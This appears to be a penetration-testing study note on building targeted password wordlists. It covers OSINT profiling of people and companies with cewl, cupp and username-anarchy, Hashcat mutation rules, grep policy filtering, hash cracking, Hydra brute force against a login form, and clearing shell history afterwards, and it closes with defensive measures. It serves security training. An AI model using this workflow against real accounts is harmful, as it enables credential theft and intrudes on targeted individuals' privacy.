#  Custom Wordlists and Rules
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** Targeting specific users or organizations with strict password policies where generic wordlists (like `rockyou.txt`) are ineffective.
>
> **FLOW:** OSINT GATHERING → BASE WORDLIST CREATION → HASHCAT RULE MUTATION → POLICY FILTERING → TARGETED ATTACK
>
> **PRIMARY CHECKS:** `cewl`, `cupp`, `hashcat -r`, `grep` regex filtering, `username-anarchy`
>
> **GOAL:** Generate highly targeted, policy-compliant password lists by mutating OSINT-derived base words, maximizing the success rate of credential cracking or brute-force attacks.

---

## 🎯 OBJECTIVE

Bypass the limitations of static, generic wordlists by leveraging Open Source Intelligence (OSINT) and target-specific password policies. By combining base words (company names, personal details) with sophisticated Hashcat mutation rules and strict regex filtering, attackers can craft custom wordlists that mirror human password creation behavior, dramatically increasing the probability of a successful compromise.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Generate website-specific wordlist
cewl https://target-company.com -d 4 -m 6 --lowercase -w company.wordlist

# Interactive personal password profiling
cupp -i

# Generate username variations from full names
./username-anarchy "Jane Smith" > usernames.txt
```

## Manual

### OSINT Collection Checklist
Gather target-specific information to seed the base wordlist:
- **Corporate:** Company name, products, internal jargon, locations, founding year.
- **Personal:** Full name, nicknames, birthdates, pet names, spouse/children names.
- **Interests:** Sports teams, hobbies, favorite bands, geographic landmarks.
- **Policy:** Minimum length, required character classes (upper, lower, digit, symbol).

> [!CHECK]  
> **Look for:**
> - Password policy hints on the registration/login page (e.g., "Must contain 1 uppercase, 1 number, 1 special character").
> - Public LinkedIn profiles revealing employment history, education, and personal milestones.
> - Company "About Us" or "Team" pages for employee names and roles.

---

# 🧭 02 — DECISION TREE

```text
                     TARGET IDENTIFIED
                          │
                          ▼
                 Gather OSINT & Password Policy
                          │
                          ▼
                 Create Base Wordlist
                 (CeWL / CUPP / Manual)
                          │
                          ▼
                 Does target have strict policy?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Create Custom   Apply Standard
              Hashcat Rules   Rules (best64)
                    │           │
                    └─────┬─────┘
                          ▼
                 Mutate Wordlist (--stdout)
                          │
                          ▼
                 Filter for Policy Compliance
                 (grep regex for length/complexity)
                          │
                          ▼
                 Execute Targeted Attack
                 (Hashcat / Hydra)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Base Wordlist Generation

> [!WHEN]  
> You need a foundational list of target-specific terms before applying mutations.

### EXPLOIT (Corporate Focus)
```bash
# Scrape target website for unique words (min 6 chars, lowercase)
cewl https://nexura-ltd.com -d 3 -m 6 --lowercase -w company.txt
```

### EXPLOIT (Personal Focus via CUPP)
```bash
# Run CUPP interactively to generate a personalized list
cupp -i
# Prompts will ask for: First Name, Surname, Nickname, Birthdate, 
# Partner's name, Pet's name, Company name, etc.
# Output: target_name.txt
```

---

## Attack Vector 2 — Hashcat Rule Mutation

> [!WHEN]  
> You need to transform base words (e.g., "Nexura") into likely password candidates (e.g., "Nexura2022!", "N3xura@").

### EXPLOIT
Create a custom rule file (`custom.rule`) tailored to the target's password policy:
```text
# custom.rule
:                   # Do nothing (keep original)
c                   # Capitalize first letter, lowercase rest
so0                 # Replace 'o' with '0'
sa@                 # Replace 'a' with '@'
$1$9$9$8            # Append '1998'
$1$9$9$8$!          # Append '1998!'
c $1$9$9$8$!        # Capitalize + append '1998!'
c sa@ $1$9$9$8$!    # Capitalize + replace 'a' with '@' + append '1998!'
```

Apply the rules to generate the mutated list:
```bash
# Generate mutated passwords and remove duplicates
hashcat --force base.txt -r custom.rule --stdout | sort -u > mut_password.list
```

---

## Attack Vector 3 — Advanced Policy Filtering

> [!WHEN]  
> The target enforces strict password complexity (e.g., 12+ chars, 1 upper, 1 lower, 1 digit, 2+ symbols), and you need to prune the mutated list to save cracking time.

### EXPLOIT
Chain `grep` commands to enforce strict regex compliance:
```bash
# Policy: 12+ chars, 1 upper, 1 lower, 1 digit, 2+ special chars
grep -E '^.{12,}$' mut_password.list | \
grep -E '[A-Z]' | \
grep -E '[a-z]' | \
grep -E '[0-9]' | \
grep -E '([!@#$%^&*].*){2,}' > policy_compliant.txt

# Additional Quality Control:
# Remove blank lines
sed '/^$/d' policy_compliant.txt > final_wordlist.txt

# Remove common dictionary words (optional)
grep -vE '^(password|admin|user|test|login)' final_wordlist.txt > clean_final.txt
```

---

## Attack Vector 4 — Targeted Execution

> [!WHEN]  
> The custom wordlist is ready for deployment against hashes or live authentication forms.

### EXPLOIT (Offline Hash Cracking)
```bash
# Crack MD5 hash with the targeted list
hashcat -a 0 -m 0 hash.txt clean_final.txt

# Show results
hashcat -m 0 hash.txt --show
```

### EXPLOIT (Online Brute Force)
```bash
# HTTP POST form brute force with custom username/password lists
hydra -L jane_smith_usernames.txt -P clean_final.txt \
      TARGET_IP -s PORT -f \
      "http-post-form://login:username=^USER^&password=^PASS^:Invalid credentials"
```

---

# 🧪 04 — VERIFICATION

After the attack:

```bash
# Verify Hashcat success
hashcat -m 0 hash.txt --show
# Expected: 97268a8ae45ac7d15c3cea4ce6ea550b:Nexura@1998!

# Verify Hydra success
# Hydra will output: [PORT][http-post-form] host: TARGET_IP login: jane password: 3n4J!!
```

> [!SUCCESS]  
> The targeted mutation successfully matched the target's password creation pattern, yielding a valid credential.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Custom wordlists contain sensitive OSINT data and should be treated as confidential engagement artifacts.

### Action
```bash
# 1. Securely delete generated wordlists
shred -u base.txt mut_password.list clean_final.txt

# 2. Clear bash history containing target names or generated files
history -c
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CUSTOM WORDLIST WORKFLOW
│
├── 1. OSINT: Gather names, dates, company terms, policy rules
├── 2. Base List: `cewl` (company) + `cupp` (personal)
├── 3. Mutation: Create `custom.rule` matching policy patterns
├── 4. Generate: `hashcat --stdout -r custom.rule | sort -u`
├── 5. Filter: Chain `grep` regex to enforce length/complexity
└── 6. Attack: Deploy via `hashcat` or `hydra`
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| Scrape Website Words | `cewl https://target.com -d 3 -m 6 -w company.txt` |
| Personal Profiling | `cupp -i` |
| Username Variations | `./username-anarchy "John Doe" > users.txt` |
| Hashcat Rule: Capitalize | `c` |
| Hashcat Rule: Replace 'a' with '@' | `sa@` |
| Hashcat Rule: Append '2022!' | `$2$0$2$2$!` |
| Apply Rules | `hashcat base.txt -r custom.rule --stdout \| sort -u > out.txt` |
| Filter: Min 8 chars | `grep -E '^.{8,}$' wordlist.txt` |
| Filter: Contains Digit | `grep -E '[0-9]' wordlist.txt` |
| Filter: 2+ Special Chars | `grep -E '([!@#$%^&*].*){2,}' wordlist.txt` |
| Remove Duplicates | `sort -u wordlist.txt > clean.txt` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| OSINT Harvesting | Unusual scraping patterns from corporate sites | Implement rate limiting; block known scraping user-agents. |
| Targeted Brute Force | High volume of failed logins for specific accounts | Enforce strict account lockout policies; deploy MFA. |
| Predictable Patterns | Passwords matching company name + year | Use breached password databases (e.g., HaveIBeenPwned) to block common patterns at creation. |
| Policy Evasion | Users creating "Password123!" to meet complexity | Implement password passphrases; use AI-driven password strength meters. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Generic wordlists are for generic targets.** Against a specific user or organization, a 10,000-line custom wordlist built from OSINT and tailored to the exact password policy will outperform a 14-million-line generic list. The key is not just gathering data, but understanding *how* humans combine that data (e.g., `Company` + `Pet` + `Year` + `!`) and encoding that logic into Hashcat rules. Always filter the output to respect the target's policy; it drastically reduces the keyspace and cracking time.

> [!TLDR]  
> **1. OSINT → 2. Base List (`cewl`/`cupp`) → 3. Mutate (`hashcat -r`) → 4. Filter (`grep`) → 5. Attack.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

